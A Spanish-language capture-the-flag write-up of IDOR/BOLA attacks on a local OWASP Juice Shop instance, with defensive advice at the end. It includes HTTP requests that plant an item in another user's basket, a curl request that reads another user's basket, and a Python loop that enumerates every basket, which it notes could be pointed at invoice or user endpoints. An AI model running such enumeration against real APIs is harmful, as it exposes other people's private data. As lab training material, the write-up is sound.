# IDOR en OWASP Juice Shop — de encontrar el fallo a automatizar su explotación

Write-up de un ataque **IDOR / BOLA** (Broken Object Level Authorization) sobre **OWASP Juice Shop**, una aplicación web vulnerable *a propósito*, pensada para practicar seguridad web en un entorno legal y controlado.

El objetivo de este write-up no es solo "resolver el reto", sino enseñar el **arco completo** de un pentester: encontrar el fallo a mano, entender *por qué* ocurre, y luego **automatizar la extracción de datos** con un script propio.

> ⚠️ **Entorno de laboratorio.** Todo lo que sigue se ha hecho contra mi propia instancia local de Juice Shop (`localhost:3000`), levantada con Docker. Hacer esto contra un sistema que no es tuyo, sin permiso, es delito.

---

## ¿Qué es un IDOR / BOLA?

Un **IDOR** (Insecure Direct Object Reference) ocurre cuando una aplicación usa un identificador que **controla el cliente** (un número de cesta, de factura, de usuario...) para acceder a un objeto, pero **no comprueba que ese objeto pertenece a quien lo pide**.

En el mundo de las APIs se llama **BOLA** (Broken Object Level Authorization) y es, a día de hoy, el **riesgo nº 1 del OWASP API Security Top 10**. Es simple de explotar y está por todas partes: basta cambiar un número en una petición.

---

## Entorno

- **OWASP Juice Shop** (contenedor Docker oficial `bkimminich/juice-shop`), en `localhost:3000`.
- **Kali Linux** (sobre WSL) como máquina atacante.
- **DevTools del navegador (F12)** para inspeccionar y copiar las peticiones a la API.
- **curl** y **Python (requests)** para reproducir y automatizar.

Autenticado como usuario, cada acción de la web dispara una llamada a la API REST (`/rest/...`, `/api/...`). Ese es el terreno de juego: no se ataca la web, se ataca su API.

---

## Parte 1 — Reto *Manipulate Basket*: meter un producto en la cesta de otro usuario

El objetivo: colar un producto en la cesta de **otro** usuario. Me encontré con **tres puertas**, dos cerradas y una abierta.

### Puerta 1 (cerrada): crear directamente en la cesta ajena

Intento crear un item apuntando directamente a la cesta de otro:

```http
POST /api/BasketItems
{"ProductId":24,"BasketId":"2","quantity":1}
```

Respuesta:

```json
{"error":"Invalid BasketId"}
```

El **POST valida** que el `BasketId` coincida con el de mi token. No puedo crear en una cesta que no es mía.

### Puerta 2 (cerrada): mover un item mío a la cesta ajena

Creo un item en **mi** cesta y luego intento cambiarle el `BasketId`:

```http
PUT /api/BasketItems/13
{"BasketId":2}
```

Respuesta:

```json
{"message":"`BasketId` cannot be updated due `noUpdate` constraint"}
```

Hay un candado `noUpdate`: **no deja cambiar** un `BasketId` que ya está puesto.

### Puerta 3 (abierta): nacer sin cesta y luego rellenar el hueco

La clave: el candado `noUpdate` prohíbe **cambiar** un valor existente, pero no **rellenar uno vacío**. Entonces:

**Paso 1 — crear un item SIN cesta** (omito el `BasketId` del cuerpo, así no hay nada que validar):

```http
POST /api/BasketItems
{"ProductId":51,"quantity":1}
```

```json
{"status":"success","data":{"id":15,"ProductId":51,"quantity":1}}
```

El item nace con `id:15` y **sin `BasketId`** (campo vacío).

**Paso 2 — rellenar ese hueco vacío con la cesta de la víctima:**

```http
PUT /api/BasketItems/15
{"BasketId":2}
```

```json
{"status":"success","data":{"ProductId":51,"BasketId":2,"id":15,"quantity":1}}
```

`success` + `BasketId:2`. El producto queda en la cesta del otro usuario. **Reto resuelto.**

> **En una frase:** el POST no me deja *nacer* en cesta ajena, y el PUT no me deja *mudarme* si ya tengo casa. Pero *nacer sin casa y luego mudarme a la del vecino* no lo previeron.

---

## Parte 2 — Reto *View Basket* + script de explotación masiva

Ahora el IDOR de lectura: `GET /rest/basket/{id}` devuelve la cesta de cualquier usuario con solo cambiar el número.

Confirmación a mano (petición mínima: solo URL + token):

```bash
curl 'http://localhost:3000/rest/basket/2' -H 'Authorization: Bearer <TU_JWT>'
```

Devuelve la cesta del `UserId: 2`, que no es la mía. El servidor **no comprueba de quién es la cesta**: IDOR confirmado.

### Automatización

Una vez confirmado el fallo en un endpoint, un bucle convierte "un fallo" en "una fuga masiva". Script en Python que recorre las cestas y extrae dueño + productos de cada una:

```python
import requests

token = "<TU_JWT_AQUI>"   # no subir tokens reales al repo
headers = {"Authorization": "Bearer " + token}

for i in range(1, 21):
    r = requests.get("http://localhost:3000/rest/basket/" + str(i), headers=headers)
    if r.status_code != 200:
        continue
    data = r.json().get("data")
    if not data:
        continue
    print("=== Cesta", i, "| UserId:", data.get("UserId"), "===")
    for p in data.get("Products", []):
        print("   -", p.get("name"))
    print()
```

Salida (resumida):

```
=== Cesta 1 | UserId: 1 ===
   - Apple Pomace
   - Berry Juice (1000ml)
=== Cesta 2 | UserId: 2 ===
   - Raspberry Juice (1000ml)
...
```

En dos segundos, el inventario de las cestas de todos los usuarios. Aquí son nombres de zumos; cambiando el endpoint por `/api/invoices/` o `/api/users/`, serían facturas o datos personales. **Ese es el salto de "cambiar un número" a "llevarse la base de datos".**

---

## La defensa

El arreglo es de una línea de lógica, aplicada **en todos los endpoints**:

- Comprobar, en **cada** operación que toque un objeto (crear, leer, modificar y rellenar incluidos), que ese objeto **pertenece al usuario del token**. Nunca fiarse del identificador que manda el cliente.
- **Detección:** iterar ids secuenciales deja un patrón muy visible en los logs → *rate limiting* y alertas ayudan a frenar la extracción masiva.

El fallo aquí fue justo ese: pusieron el candado en el POST y en el *cambio*, pero se olvidaron del *relleno* y del GET de lectura. Un hueco en la lógica de autorización.

---

## Qué aprendí

- **Encontrar** un IDOR es trabajo humano: probar, cambiar un número, **leer los errores** (cada error —`Invalid BasketId`, `noUpdate`, `401`— fue una pista que me llevó al siguiente paso).
- **Explotarlo a escala** es un bucle tonto. Lo difícil y valioso es encontrarlo; automatizarlo es trivial.
- DevTools (F12) + curl + Python son suficientes para todo esto; no hacen falta herramientas exóticas.
- La diferencia entre un script kiddie y alguien con criterio es saber explicar **cómo se defiende** lo que acabas de romper.

---

## Buenas prácticas de este repo

- El token JWT va como **placeholder** (`<TU_JWT_AQUI>`): **nunca** se suben credenciales, tokens ni cookies a un repositorio.
- Hecho íntegramente en un **entorno de laboratorio propio** y legal (OWASP Juice Shop).
